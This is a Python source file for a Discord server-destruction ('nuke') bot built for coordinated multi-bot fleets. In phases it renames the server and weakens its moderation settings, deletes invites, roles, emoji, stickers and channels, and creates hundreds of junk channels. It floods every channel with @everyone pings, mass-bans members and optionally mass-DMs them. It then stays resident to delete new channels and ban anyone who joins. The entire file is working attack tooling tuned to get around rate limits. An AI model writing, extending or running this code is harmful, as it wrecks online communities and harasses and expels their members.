"""
omega.py — full-spectrum server takeover.

Pipeline phases run in order and every phase is independently fatal: one
that dies is logged and the next runs. All fan-out goes through
``core.bounded_map`` so a 500-channel guild never queues more than a few
dozen live HTTP tasks, and every phase returns a count dict the console
prints as a report.

Configuration lives in the ``omega`` block of config.json. Anything absent
falls back to the shared keys (server_name, channel_name, message pools).
"""

from __future__ import annotations

import asyncio
import os
import time

import discord

from core import (
    all_members,
    bind_client,
    bounded_map,
    call,
    channel_snapshot,
    client_proxy,
    env_int,
    FAILED,
    giveups,
    GOVERNOR,
    log,
    NUMBER_ERRORS,
    pick,
    RATELIMIT_WAIT,
    render,
    sendable_text_channels,
    THROUGHPUT,
    undeletable_channel_ids,
)
import media
from settings import (
    TOKEN,
    ban_member,
    keep_branding,
    load_config,
    load_guild_asset,
    load_guild_icon,
)

TAG = "[OMEGA]"
REASON = "omega"

MAIN = load_config()
_OMEGA = MAIN.get("omega") if isinstance(MAIN.get("omega"), dict) else {}


def _int(key: str, default: int, low: int, high: int) -> int:
    try:
        return max(low, min(int(_OMEGA.get(key, default)), high))
    except NUMBER_ERRORS:
        # `{"omega": {"channels": 1e400}}` is valid JSON and parses to inf;
        # int(inf) is OverflowError, which used to stop this module at import.
        return max(low, min(int(default), high))


def _flag(key: str, default: bool = True) -> bool:
    value = _OMEGA.get(key, default)
    if isinstance(value, str):
        return value.strip().lower() in ("1", "true", "yes", "on")
    return bool(value)


def _pool(omega_key: str, shared_key: str | None, fallback: list[str]) -> list[str]:
    for raw in (_OMEGA.get(omega_key), MAIN.get(shared_key) if shared_key else None):
        if isinstance(raw, list):
            cleaned = [str(item).strip() for item in raw if str(item).strip()]
            if cleaned:
                return cleaned
    return fallback


SERVER_NAME = (str(MAIN.get("server_name") or "").strip() or "nuked")[:100]
CHANNEL_NAME = (str(MAIN.get("channel_name") or "").strip() or "nuked")[:100]
WEBHOOK_NAME = (str(MAIN.get("webhook_name") or "").strip() or "omega-{rand}")[:80]
# Guild "about" text and per-channel topic. Optional, so an empty string simply
# means the field is left alone rather than blanked.
SERVER_DESCRIPTION = str(MAIN.get("server_description") or "").strip()[:1900]
CHANNEL_TOPIC = str(MAIN.get("channel_topic") or "").strip()[:1024]

CHANNEL_BUDGET = _int("channels", 250, 1, 500)
CHANNEL_CONCURRENCY = _int("channel_concurrency", 16, 1, 40)
MESSAGES_PER_CHANNEL = _int("messages_per_channel", 10, 1, 100)
WEBHOOK_BURST = _int("webhook_messages_per_channel", 30, 1, 200)
# Webhook *creation* is one of Discord's hardest per-guild limits. This is the
# whole fleet's budget, not per channel; sharded evenly across the bots.
WEBHOOK_COUNT = _int("webhooks", 5, 0, 10)
THREADS_PER_CHANNEL = _int("threads_per_channel", 3, 0, 25)
# Fleet-wide ceiling on thread creations. Discord's thread bucket is tiny and
# its 429 retry_after runs into minutes; a per-channel multiplier on a 300-channel
# guild is how a run turns into an hour of waiting.
THREAD_BUDGET = _int("thread_budget", 24, 0, 200)
ROLES_TO_CREATE = _int("roles_to_create", 0, 0, 50)
# Channels held in flight during a flood. The per-channel bucket is 5 messages
# per 5 s, so throughput scales with how many channels are being written to at
# once, up to the bot's 50 req/s global. Ten workers cannot fill it; this can.
FLOOD_CONCURRENCY = _int("flood_concurrency", 64, 1, 100)

BAN_MEMBERS = _flag("ban_members", True)
MASS_DM = _flag("mass_dm", False)
GOD_ROLE = _flag("god_role", False)
AUTONUKE = _flag("autonuke", True)
LEAVE_AFTER = _flag("leave_after", False)

# A launcher that wants the pipeline to finish and exit sets this, even when the
# config has autonuke on. Without it a fleet run never returns and whatever
# waits on the child (the Deploy tab, nuke_fleet) waits forever.
ONESHOT = os.environ.get("OMEGA_ONESHOT", "").strip().lower() in ("1", "true", "yes", "on")

# A launcher can pin the run to specific guilds; empty means every guild the
# token is in, which is what a bare `python functions/omega.py` has always done.
TARGET_GUILDS = {
    part.strip() for part in os.environ.get("GUILD_IDS", "").split(",") if part.strip()
}


def _targeted(guild: discord.Guild) -> bool:
    return not TARGET_GUILDS or str(guild.id) in TARGET_GUILDS


# A fleet run puts every bot in the same guild. Destructive and additive phases
# are sharded by bot so five processes do not each try to create the whole
# channel budget (Discord caps a guild at 500 channels), and so deletes do not
# race each other. Broadcast phases (flood) stay on every channel on purpose:
# each token carries its own per-channel bucket, so five bots put five times
# the messages into the same channel.
BOT_INDEX = env_int("BOT_INDEX", 0, 0)
BOT_COUNT = env_int("BOT_COUNT", 1, 1)


def _shard(items: list) -> list:
    if BOT_COUNT <= 1:
        return items
    return items[BOT_INDEX::BOT_COUNT]


def _singleton() -> bool:
    """True for the one process that may run a once-per-run phase.

    Rebrand, invites, roles, emoji, god, ban and dm are not additive per bot:
    five processes doing them means five "omega" roles, five icon uploads and
    four sets of guaranteed 404s. Only shard 0 runs them.
    """
    return BOT_INDEX == 0

CHANNEL_POOL = _pool("channel_messages", "channel_messages", ["@everyone @here nuked"])
WEBHOOK_POOL = _pool("webhook_messages", "webhook_messages", CHANNEL_POOL)
DM_POOL = _pool("dm_messages", "dm_messages", [])
THREAD_NAME = "omega-{rand}"

DEFAULT_PHASES = (
    "rebrand",
    "invites",
    "roles",
    "emoji",
    "purge",
    "create",
    "flood",
    "webhooks",
    "threads",
    "ban",
    "god",
    "dm",
)


def _phase_plan() -> list[str]:
    raw = _OMEGA.get("phases")
    if isinstance(raw, list):
        wanted = [str(item).strip().lower() for item in raw if str(item).strip()]
        if wanted:
            return [phase for phase in wanted if phase in DEFAULT_PHASES]
    return list(DEFAULT_PHASES)


intents = discord.Intents.all()
bot = discord.Client(intents=intents, proxy=client_proxy(), max_ratelimit_timeout=RATELIMIT_WAIT)
ACTIVE: set[int] = set()


# --------------------------------------------------------------------------
# phases
# --------------------------------------------------------------------------
def _settings_match(guild, verification, content_filter, notifications) -> bool:
    """True when the guild already reads back every setting the phase would send.

    `default_notifications` is not in a guild read-back on every API version, so
    a missing value counts as a mismatch: sending the PATCH is cheaper than
    assuming a setting landed when it was never read.
    """
    return (
        getattr(guild, "verification_level", None) == verification
        and getattr(guild, "explicit_content_filter", None) == content_filter
        and getattr(guild, "default_notifications", None) == notifications
    )


async def phase_rebrand(guild: discord.Guild) -> dict:
    if not _singleton():
        return {"rebranded": "skipped"}
    started = time.perf_counter()
    # A run that renames the guild is a guild PATCH, and the operator who set
    # the branding from the panel does not want it rewritten under them. The
    # settings below still go out: those are the "lock the server down" half.
    held = keep_branding()
    if held:
        log(TAG, "branding kept — keep_branding is on")
    icon = None if held else load_guild_icon("nuke_bot.png")
    banner = None if held else load_guild_asset("server_banner_path")
    splash = None if held else load_guild_asset("server_splash_path")
    # A COMMUNITY guild refuses verification below "medium" and a content
    # filter below "all members" (400 GUILD_VERIFICATION_LEVEL_INSUFFICIENT),
    # which fails the whole edit and drops the description with it. Pick the
    # floor the guild's own features demand.
    community = "COMMUNITY" in (guild.features or [])
    kwargs: dict = {
        "verification_level": (discord.VerificationLevel.medium if community
                               else discord.VerificationLevel.none),
        "explicit_content_filter": (discord.ContentFilter.all_members if community
                                    else discord.ContentFilter.disabled),
        "default_notifications": discord.NotificationLevel.all_messages,
    }
    if not held:
        kwargs["name"] = SERVER_NAME
    if icon:
        kwargs["icon"] = icon
    # Discord accepts a description on a guild watchers can see even without
    # COMMUNITY: it is a plain guild field and the PATCH keeps it. Send it when
    # configured and let the read-back say whether it held, instead of deciding
    # for the guild before asking.
    if SERVER_DESCRIPTION and not held:
        kwargs["description"] = SERVER_DESCRIPTION
    # Banner and splash are premium-tier gates. Send them when configured; a
    # guild below the tier has the field dropped by the API, which the read-back
    # reports as "gated" rather than as a failed edit.
    if banner:
        kwargs["banner"] = banner
    if splash:
        kwargs["splash"] = splash
    # A kept-branding pass with every setting already at target is a guild PATCH
    # that changes nothing - and that bucket hands back the 20-minute wait. Skip
    # the edit when the guild already reads back exactly what would be sent.
    if held and _settings_match(
        guild,
        kwargs["verification_level"],
        kwargs["explicit_content_filter"],
        kwargs["default_notifications"],
    ):
        log(TAG, "settings already at target — no guild edit")
        return {
            "rebranded": "kept",
            "icon": "kept",
            "description": "kept",
            "banner": "kept",
            "splash": "kept",
            "fields": "branding kept, settings already at target",
            "gated": [],
            "ms": round((time.perf_counter() - started) * 1000),
        }
    result = await call(lambda: guild.edit(**kwargs), label=TAG)
    if result is FAILED and not held:
        result = await call(lambda: guild.edit(name=SERVER_NAME), label=TAG)
    if held:
        return {
            "rebranded": "kept",
            "icon": "kept",
            "description": "kept",
            "banner": "kept",
            "splash": "kept",
            "fields": ("branding kept, settings sent" if result is not FAILED
                       else "branding kept, settings failed"),
            "gated": [],
            "ms": round((time.perf_counter() - started) * 1000),
        }
    landed = getattr(result, "description", "") or ""
    held_banner = getattr(result, "banner", None)
    held_splash = getattr(result, "splash", None)
    asked = 0
    kept = 0
    gates = []
    if SERVER_DESCRIPTION:
        asked += 1
        if landed == SERVER_DESCRIPTION:
            kept += 1
        else:
            gates.append("description")
    for label, sent, held in (("banner", banner, held_banner), ("splash", splash, held_splash)):
        if not sent:
            continue
        asked += 1
        if held:
            kept += 1
        else:
            gates.append(label)
    return {
        "rebranded": result is not FAILED,
        "icon": bool(icon),
        "description": landed if SERVER_DESCRIPTION else "unset",
        "banner": "sent" if banner and held_banner else ("gated" if banner else "unset"),
        "splash": "sent" if splash and held_splash else ("gated" if splash else "unset"),
        "fields": f"{kept}/{asked} extra field(s) held" if asked else "name/icon only",
        "gated": gates,
        "ms": round((time.perf_counter() - started) * 1000),
    }


async def phase_invites(guild: discord.Guild) -> dict:
    if not _singleton():
        return {"invites": "skipped"}
    invites = await call(lambda: guild.invites(), label=TAG)
    if invites is FAILED:
        return {"invites": 0}
    deleted, _ = await bounded_map(
        lambda invite: call(lambda: invite.delete(reason=REASON), label=TAG, gone_ok=True),
        invites,
        concurrency=16,
        label=f"{TAG} invite",
        progress_every=0,
    )
    return {"invites": len(invites), "deleted": deleted}


async def phase_roles(guild: discord.Guild) -> dict:
    if not _singleton():
        return {"roles_deleted": "skipped"}
    me = guild.me
    ceiling = me.top_role.position if me else 0
    own_roles = {role.id for role in me.roles} if me else set()
    targets = [
        role
        for role in guild.roles
        if not role.is_default()
        and role.position < ceiling
        and role.id not in own_roles
        and not role.managed
    ]
    deleted, _ = await bounded_map(
        lambda role: call(lambda: role.delete(reason=REASON), label=TAG, gone_ok=True),
        targets,
        concurrency=16,
        label=f"{TAG} role",
        progress_every=0,
    )
    created = 0
    existing = {role.name for role in guild.roles}
    for index in range(ROLES_TO_CREATE):
        name = render("omega-role-{i}", index)[:100]
        if name in existing:
            # Repeated runs must not stack omega-role-0 four times; a role with
            # the name already means this cycle's budget is spent.
            continue
        role = await call(
            lambda i=index: guild.create_role(
                name=render("omega-role-{i}", i)[:100],
                permissions=discord.Permissions.all(),
                colour=discord.Colour.random(),
                reason=REASON,
            ),
            label=TAG,
        )
        if role is not FAILED:
            created += 1
    return {"roles_deleted": deleted, "roles_created": created}


async def phase_god(guild: discord.Guild) -> dict:
    if not GOD_ROLE:
        return {"god_role": "disabled"}
    if not _singleton():
        return {"god_role": "skipped"}
    # Reuse the god role across cycles instead of minting a new one every run.
    role = discord.utils.get(guild.roles, name="omega")
    if role is None:
        role = await call(
            lambda: guild.create_role(
                name="omega",
                permissions=discord.Permissions.all(),
                colour=discord.Colour.dark_red(),
                reason=REASON,
            ),
            label=TAG,
        )
    if role is FAILED:
        return {"god_role": False}

    async def grant(member: discord.Member) -> bool:
        if member.bot or member.id == bot.user.id or member.guild_permissions.administrator:
            return True
        return (await call(lambda: member.add_roles(role, reason=REASON), label=TAG)) is not FAILED

    members = await all_members(guild)
    granted, failed = await bounded_map(
        grant, members, concurrency=16, label=f"{TAG} god", progress_every=0
    )
    return {"god_role": True, "granted": granted, "failed": failed}


async def phase_emoji(guild: discord.Guild) -> dict:
    if not _singleton():
        return {"emojis": "skipped"}
    emojis = list(guild.emojis)
    stickers = list(guild.stickers)
    emoji_ok, _ = await bounded_map(
        lambda emoji: call(lambda: emoji.delete(reason=REASON), label=TAG, gone_ok=True),
        emojis,
        concurrency=16,
        label=f"{TAG} emoji",
        progress_every=0,
    )
    sticker_ok, _ = await bounded_map(
        lambda sticker: call(lambda: sticker.delete(reason=REASON), label=TAG, gone_ok=True),
        stickers,
        concurrency=16,
        label=f"{TAG} sticker",
        progress_every=0,
    )
    return {"emojis": emoji_ok, "stickers": sticker_ok}


async def phase_purge(guild: discord.Guild) -> dict:
    keep = undeletable_channel_ids(guild)
    channels = [channel for channel in _shard(channel_snapshot(guild)) if channel.id not in keep]
    deleted, failed = await bounded_map(
        # Three attempts, not five: a delete bucket that is handing out
        # minute-long retry_after values is not going to clear inside one phase,
        # and the leftovers are exactly what the next cycle's purge is for.
        lambda channel: call(lambda: channel.delete(reason=REASON), attempts=3, label=TAG, gone_ok=True),
        channels,
        concurrency=16,
        label=f"{TAG} purge",
        progress_every=25,
    )
    return {"channels": len(channels), "deleted": deleted, "failed": failed}


async def phase_create(guild: discord.Guild) -> dict:
    # Top up to the budget instead of minting a fresh budget every cycle.
    # Channel deletes are rate limited hard enough that a purge cannot always
    # clear the previous cycle, and creating blind makes the guild grow without
    # bound — 120 channels per pass on a purge that only lands 100 is +20 a pass.
    #
    # When the name template is index-based (`nuke-{i}`) the name *is* the slot,
    # so the top-up is exact: create the indices whose names are missing. A
    # `{rand}` template has no identity to match, so it falls back to counting,
    # which can overshoot slightly when five bots count at once — the next purge
    # trims it. Either way creation is rate limited, so retry the remainder.
    def make(index: int):
        name = render(CHANNEL_NAME, index)[:100] or f"nuked-{index}"
        topic = render(CHANNEL_TOPIC, index)[:1024] if CHANNEL_TOPIC else None
        return call(
            lambda: guild.create_text_channel(name, topic=topic, reason=REASON),
            label=TAG,
        )

    indexed = "{i}" in CHANNEL_NAME or "{n}" in CHANNEL_NAME
    created = failed = 0
    # A fresh connection can reach this phase with a partially populated cache;
    # counting from that view reads as "everything is missing" and one bot then
    # mints a full slice on top of a guild that already had the budget. One
    # fetch makes the view authoritative.
    fresh = await call(lambda: guild.fetch_channels(), label=TAG)
    snapshot = fresh if fresh is not FAILED else channel_snapshot(guild)
    first_existing = len(snapshot)

    for _ in range(3):
        if fresh is not FAILED:
            channels = list(fresh)
        else:
            channels = sendable_text_channels(guild)
        if indexed:
            have = {channel.name for channel in channels}
            # Partition by index, not by position in a filtered list: each bot
            # owns a fixed modulo class, so two bots that fetch a moment apart
            # can never both claim the same slot.
            budget = [
                index for index in range(CHANNEL_BUDGET)
                if index % BOT_COUNT == BOT_INDEX
                and render(CHANNEL_NAME, index)[:100] not in have
            ]
        else:
            text = [c for c in channels if isinstance(c, discord.TextChannel)]
            missing = max(0, CHANNEL_BUDGET - len(text))
            budget = [
                index for index in range(missing)
                if index % BOT_COUNT == BOT_INDEX
            ]
        if not budget:
            break
        before = giveups()
        ok, bad = await bounded_map(
            make,
            budget,
            concurrency=CHANNEL_CONCURRENCY,
            label=f"{TAG} create",
            progress_every=10,
        )
        created += ok
        failed += bad
        if giveups() > before:
            # A closed bucket answers every create in the round with a wait
            # longer than the ceiling. Another round spends the same requests
            # for the same give-ups, so the phase stops where it is.
            log(TAG, "create: bucket is closed — stopping")
            break
        if ok == 0:
            break
        await asyncio.sleep(0.5)
        # Refresh so the next round sees what this one created.
        fresh = await call(lambda: guild.fetch_channels(), label=TAG)
    return {"created": created, "failed": failed, "existing": first_existing}


async def phase_flood(guild: discord.Guild) -> dict:
    channels = sendable_text_channels(guild)
    if not channels or not CHANNEL_POOL:
        return {"channels": 0, "messages": 0}
    every = media.attach_every()
    await media.load_pool()
    log(TAG, f"flood media: one file every {every} send(s) · {media.available()} ready")
    sent = pings = files = failed = 0
    attempts = 0
    mentions = discord.AllowedMentions(everyone=True, roles=True, users=True)
    started = time.perf_counter()
    stop = asyncio.Event()

    async def reporter() -> None:
        while not stop.is_set():
            try:
                await asyncio.wait_for(stop.wait(), timeout=3.0)
                return
            except asyncio.TimeoutError:
                pass
            elapsed = max(time.perf_counter() - started, 0.01)
            log(
                TAG,
                f"flood {sent} msgs · {sent / elapsed:.1f} msg/s average · "
                f"{THROUGHPUT.rate('ping'):.0f} ping/s now · gov={GOVERNOR.rps:.0f}rps",
            )

    async def blast(channel: discord.TextChannel) -> None:
        nonlocal sent, pings, files, failed, attempts
        body = pick(CHANNEL_POOL)
        # {i} is the send number, so a pool of templates reads as a sequence in
        # the channel instead of the same literal line repeated.
        body = render(body, attempts)
        # One file every `attach_every` sends, cycle through the pool. The File
        # is built inside the callable because a retry needs a fresh one: a
        # File whose fp has been read once cannot be re-sent.
        wants_file = every > 0 and media.available() > 0 and attempts % every == 0
        attempts += 1
        if wants_file:
            message = await call(
                lambda: channel.send(
                    body, file=media.next_file(), allowed_mentions=mentions
                ),
                label=TAG,
            )
        else:
            message = await call(
                lambda: channel.send(body, allowed_mentions=mentions),
                label=TAG,
            )
        if message is FAILED:
            failed += 1
            return
        sent += 1
        if wants_file:
            files += 1
        if "@everyone" in body or "@here" in body:
            pings += 1
            THROUGHPUT.record("ping")

    monitor = asyncio.create_task(reporter())
    try:
        # One message per channel per pass, not N messages per channel back to
        # back. Each token's per-channel bucket is 5 per 5 s; looping a single
        # channel burns its bucket and eats 429s. A pass over 400 channels at
        # 64 in flight takes ~6 s, which is exactly the spacing the bucket
        # wants, so every send lands first try.
        for _ in range(MESSAGES_PER_CHANNEL):
            await bounded_map(
                blast,
                channels,
                concurrency=min(FLOOD_CONCURRENCY, max(1, len(channels))),
                label=f"{TAG} flood",
                progress_every=0,
            )
    finally:
        stop.set()
        monitor.cancel()
        await asyncio.gather(monitor, return_exceptions=True)
    elapsed = max(time.perf_counter() - started, 0.01)
    log(TAG, f"flood peak: {sent / elapsed:.1f} msg/s over {elapsed:.1f}s")
    return {
        "channels": len(channels),
        "messages": sent,
        "pings": pings,
        "files": files,
        "failed": failed,
        "msg_per_s": round(sent / elapsed, 1),
    }


async def phase_webhooks(guild: discord.Guild) -> dict:
    if not WEBHOOK_BURST or WEBHOOK_COUNT <= 0:
        return {"webhooks": 0, "messages": 0}
    channels = sendable_text_channels(guild)
    if not channels:
        return {"webhooks": 0, "messages": 0}
    # Discord rate-limits webhook creation hard (2 per 10 minutes per guild in
    # practice), so this phase never creates one per channel. It creates
    # `omega.webhooks` in total, sharded across the fleet, and spends the
    # budget on messages instead.
    slots = [
        index for index in range(WEBHOOK_COUNT) if BOT_COUNT <= 1 or index % BOT_COUNT == BOT_INDEX
    ]
    targets = [channels[index % len(channels)] for index in slots]
    every = media.attach_every()
    await media.load_pool()
    log(TAG, f"webhook media: one file every {every} send(s) · {media.available()} ready")
    created = sent = files = 0
    attempts = 0

    async def one(channel: discord.TextChannel) -> None:
        nonlocal created, sent, files, attempts
        hook = await call(
            lambda: channel.create_webhook(name=render(WEBHOOK_NAME)[:80], reason=REASON),
            label=TAG,
        )
        if hook is FAILED:
            return
        created += 1
        for _ in range(WEBHOOK_BURST):
            attach = every > 0 and media.available() > 0 and attempts % every == 0
            attempts += 1
            # Same rule as the channel pool: {i} is the send number.
            body = render(pick(WEBHOOK_POOL), attempts)
            if attach:
                result = await call(
                    lambda: hook.send(
                        content=body,
                        username=render(WEBHOOK_NAME)[:80],
                        file=media.next_file(),
                        allowed_mentions=discord.AllowedMentions(
                            everyone=True, roles=True, users=True
                        ),
                    ),
                    label=TAG,
                )
            else:
                result = await call(
                    lambda: hook.send(
                        content=body,
                        username=render(WEBHOOK_NAME)[:80],
                        allowed_mentions=discord.AllowedMentions(
                            everyone=True, roles=True, users=True
                        ),
                    ),
                    label=TAG,
                )
            if result is not FAILED:
                sent += 1
                if attach:
                    files += 1
        await call(lambda: hook.delete(reason=REASON), label=TAG, gone_ok=True)

    await bounded_map(
        one, targets, concurrency=min(4, max(1, len(targets))),
        label=f"{TAG} webhook", progress_every=0,
    )

    leftovers = await call(lambda: guild.webhooks(), label=TAG)
    if leftovers is not FAILED:
        await bounded_map(
            lambda hook: call(lambda: hook.delete(reason=REASON), label=TAG, gone_ok=True),
            leftovers,
            concurrency=6,
            label=f"{TAG} webhook-clean",
            progress_every=0,
        )
    return {"webhooks": created, "messages": sent, "files": files}


async def phase_threads(guild: discord.Guild) -> dict:
    if THREADS_PER_CHANNEL <= 0 or THREAD_BUDGET <= 0:
        return {"threads": 0}
    channels = sendable_text_channels(guild)
    if not channels:
        return {"threads": 0}
    # Thread creation is a guild-level bucket and one of Discord's meanest:
    # parallel creates just manufacture 429s with minute-long retry_after, and
    # a 300-channel guild would otherwise ask for 600 threads. Spend a small
    # fleet-wide budget instead, sequentially, and stop early on a cold streak.
    budget = [index for index in range(THREAD_BUDGET)][BOT_INDEX::BOT_COUNT]
    every = media.attach_every()
    await media.load_pool()
    log(TAG, f"thread media: one file every {every} send(s) · {media.available()} ready")
    created = files = 0
    streak = 0
    attempts = 0

    for slot in budget:
        channel = channels[slot % len(channels)]
        index = slot // len(channels)
        thread = await call(
            lambda: channel.create_thread(
                name=render(THREAD_NAME, index)[:100],
                type=discord.ChannelType.public_thread,
                reason=REASON,
            ),
            label=TAG,
        )
        if thread is FAILED:
            streak += 1
            if streak >= 3:
                log(TAG, "threads: three misses in a row, bucket is closed — moving on")
                break
            continue
        streak = 0
        created += 1
        wants_file = every > 0 and media.available() > 0 and attempts % every == 0
        attempts += 1
        text = render(pick(CHANNEL_POOL), attempts)
        if wants_file:
            sent = await call(
                lambda: thread.send(
                    text,
                    file=media.next_file(),
                    allowed_mentions=discord.AllowedMentions(everyone=True, roles=True, users=True),
                ),
                label=TAG,
            )
        else:
            sent = await call(
                lambda: thread.send(
                    text,
                    allowed_mentions=discord.AllowedMentions(everyone=True, roles=True, users=True),
                ),
                label=TAG,
            )
        if sent is not FAILED and wants_file:
            files += 1
    return {"threads": created, "budget": len(budget), "files": files}


async def phase_ban(guild: discord.Guild) -> dict:
    if not BAN_MEMBERS:
        return {"banned": "disabled"}
    if not _singleton():
        return {"banned": "skipped"}
    me = guild.me
    if me is None or not me.guild_permissions.ban_members:
        return {"banned": 0, "error": "no ban permission"}
    members = await all_members(guild)
    targets = [
        member
        for member in members
        if member.id != bot.user.id and not member.guild_permissions.administrator
    ]
    banned, failed = await bounded_map(
        lambda member: call(lambda: ban_member(member, REASON), label=TAG),
        targets,
        concurrency=16,
        label=f"{TAG} ban",
        progress_every=0,
    )
    return {"banned": banned, "failed": failed}


async def phase_dm(guild: discord.Guild) -> dict:
    if not MASS_DM or not DM_POOL:
        return {"dms": "disabled"}
    if not _singleton():
        return {"dms": "skipped"}
    members = await all_members(guild)
    targets = [member for member in members if not member.bot and member.id != bot.user.id]
    # The pool is templates: {i} is the member's slot in the send order, so two
    # people never get the identical line with the same number in it.
    order = {member.id: index for index, member in enumerate(targets)}

    async def send(member: discord.Member) -> bool:
        embed = discord.Embed(description=render(pick(DM_POOL), order.get(member.id, 0)),
                              colour=0xFF0000)
        if bot.user and bot.user.avatar:
            embed.set_thumbnail(url=bot.user.avatar.url)
        return (await call(lambda: member.send(embed=embed), label=TAG)) is not FAILED

    sent, failed = await bounded_map(
        send, targets, concurrency=16, label=f"{TAG} dm", progress_every=0
    )
    return {"dms": sent, "failed": failed}


PHASE_TABLE = {
    "rebrand": phase_rebrand,
    "invites": phase_invites,
    "roles": phase_roles,
    "god": phase_god,
    "emoji": phase_emoji,
    "purge": phase_purge,
    "create": phase_create,
    "flood": phase_flood,
    "webhooks": phase_webhooks,
    "threads": phase_threads,
    "ban": phase_ban,
    "dm": phase_dm,
}


async def takeover(guild: discord.Guild) -> dict:
    ACTIVE.add(guild.id)
    log(TAG, f"=== {guild.name!r} ({guild.id}) — {guild.member_count or len(guild.members)} members ===")
    report: dict[str, dict] = {}
    try:
        for name in _phase_plan():
            phase = PHASE_TABLE.get(name)
            if phase is None:
                continue
            try:
                report[name] = await phase(guild)
            except asyncio.CancelledError:
                raise
            except Exception as exc:
                report[name] = {"error": str(exc)[:160]}
            log(TAG, f"{name}: {report[name]}")
        if LEAVE_AFTER:
            await call(lambda: guild.leave(), label=TAG)
        return report
    finally:
        ACTIVE.discard(guild.id)


# --------------------------------------------------------------------------
# events
# --------------------------------------------------------------------------
@bot.event
async def on_ready() -> None:
    bind_client(bot)
    log(TAG, f"{bot.user} online — {len(bot.guilds)} guild(s)")
    log(TAG, f"phases: {', '.join(_phase_plan())}")
    log(
        TAG,
        f"channels={CHANNEL_BUDGET} msgs/ch={MESSAGES_PER_CHANNEL} "
        f"webhook_burst={WEBHOOK_BURST} threads/ch={THREADS_PER_CHANNEL} "
        f"thread_budget={THREAD_BUDGET}",
    )
    guilds = [guild for guild in bot.guilds if _targeted(guild)]
    if TARGET_GUILDS:
        log(TAG, f"restricted to {len(guilds)} of {len(bot.guilds)} guild(s)")
    if BOT_COUNT > 1:
        log(TAG, f"shard {BOT_INDEX + 1}/{BOT_COUNT} — owned phases split, flood shared")
    await bounded_map(
        takeover, guilds, concurrency=3, label=f"{TAG} guild", progress_every=0
    )
    log(TAG, "pipeline drained")
    if AUTONUKE and not ONESHOT:
        log(TAG, "resident — waiting for joins")
        return
    # One-shot run: drained means done. Leaving the gateway open strands any
    # launcher waiting on this child, so close and let run() return.
    await bot.close()
    log(TAG, "gateway closed — exiting")


@bot.event
async def on_guild_join(guild: discord.Guild) -> None:
    if not AUTONUKE or not _targeted(guild):
        return
    log(TAG, f"joined {guild.name!r} ({guild.id}) — autorepeat")
    asyncio.create_task(takeover(guild))


@bot.event
async def on_guild_channel_create(channel: discord.abc.GuildChannel) -> None:
    if not AUTONUKE or channel.guild is None or not _targeted(channel.guild):
        return
    if channel.guild.id in ACTIVE:
        return
    if channel.id in undeletable_channel_ids(channel.guild):
        return
    await asyncio.sleep(0.1)
    await call(lambda: channel.delete(reason="omega-lockdown"), label=TAG, gone_ok=True)


@bot.event
async def on_member_join(member: discord.Member) -> None:
    if not AUTONUKE or member.id == bot.user.id or not _targeted(member.guild):
        return
    if member.guild_permissions.administrator:
        return
    await asyncio.sleep(0.05)
    await call(lambda: ban_member(member, REASON), label=TAG)


if __name__ == "__main__":
    if not TOKEN:
        log(TAG, "no token configured")
        raise SystemExit(1)
    log(TAG, "starting")
    bot.run(TOKEN)
